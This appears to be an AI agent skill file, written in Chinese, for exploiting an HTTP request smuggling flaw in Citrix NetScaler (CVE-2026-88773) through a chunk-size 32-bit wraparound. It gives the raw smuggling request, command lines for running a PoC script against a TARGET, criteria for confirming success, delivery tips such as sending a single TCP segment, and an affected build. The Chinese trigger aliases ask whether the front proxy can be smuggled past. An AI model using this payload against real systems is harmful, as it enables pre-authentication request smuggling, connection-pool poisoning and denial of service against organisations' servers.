---
name: netscaler-chunk-u32-smuggle
aliases: ["citrix前面那层能走私吗", "chunk长度溢出打走私", "分块大小回绕能绕过吗", "前置代理能拆开请求吗"]
description: 'Use when Citrix NetScaler fronts HTTP: chunk-size u32 wrap causes request smuggling.'
tags: [netscaler, citrix, http-smuggling, chunked, preauth, nsppe, cve-2026-88773]
---

# CVE-2026-88773 — NetScaler nsppe chunk-size u32 回绕 → HTTP 请求走私

`chunk-size` 用 **32 位**累加器：`100000005`（9 个 hex 位，= 0x1_0000_0005）在 u32 里截成 **5**。前端的 NetScaler 只消费 5 字节 body 就认为请求完成，后面的字节被当成**下一个请求**。无认证，只要能到 HTTP vserver。

## 机制

```
POST /wrap HTTP/1.1
Host: poc
Transfer-Encoding: chunked

100000005        <- 0x1_0000_0005，u32 & 0xFFFFFFFF == 5
AAAAA            <- 恰好 5 字节
0

GET /SMUGGLED HTTP/1.1
Host: poc
```

- **Flow A（64 位后端）**：后端算出 4,294,967,301，永远等不到 body → 连接 wedge/desync。前端可能 502/504。
- **Flow B（32 位后端）**：两端都截断 → 两个请求各自完成，客户端收到**两个响应**，第二个是 `/SMUGGLED`。

## 打

```bash
python3 88773.py TARGET --port 443                 # TLS（默认 443/8443 走 TLS）
python3 88773.py TARGET --port 80 --plain --sni poc
python3 88773.py TARGET --flow both -v
```

单 TCP 段 122 字节：前 85 字节（POST + chunk framing + `0\r\n\r\n`）由 NetScaler 转发，尾 37 字节（`GET /SMUGGLED`）被当作 pipeline 请求 #2。

## 判据（必须先跑基线，否则全是假阳性）

| 测试 | 预期（正常设备） | 含义 |
|---|---|---|
| 普通 chunked POST（`5\r\nAAAAA\r\n0`） | **1 个**响应 | 前端转发 chunked 正常 |
| 2 个 pipelined GET | **2 个**响应 | 连接复用正常，双响应不是设备特性 |
| Flow A | timeout / 无响应 | desync wedge |
| Flow B | **>=2 响应且出现 `/SMUGGLED`** | 走私确认 |

**只有 `/SMUGGLED` 出现在响应里才算走私成功**；单看 timeout 或双响应会被普通 pipeline 行为骗。

## 坑

- `--sni` 在 `--plain` 下只当 Host 头，不做 TLS；端口 443 但设备说 HTTP 时必须 `--plain`。
- 后端若是 64 位（大多数现代），只会 wedge —— 价值是**连接池毒化/DoS**，不是双请求执行。
- 单发一条 TCP 段（`TCP_NODELAY`），拆包会破坏 framing。
- 与 CVE-2026-88772（DTLS 内存溢出，Gateway VPN vServer）不同洞、不同面：这个打 HTTP vserver，那个打 UDP/DTLS。

## 影响版本

NetScaler 14.1 build 12.30.nc 实测中招（2023-11-22 构建）。判面用 `OPTIONS`/banner 或管理面版本；NetScaler 补丁按 build 号走，别按 13.x/14.x 大版本猜。

## 来源

`Fyyre/CVE-2026-88773`（494 行纯 stdlib PoC，含 Flow A/B + 两条基线控制）；原始分析 `Scyrix-LLC/CVE-2026-88773`。
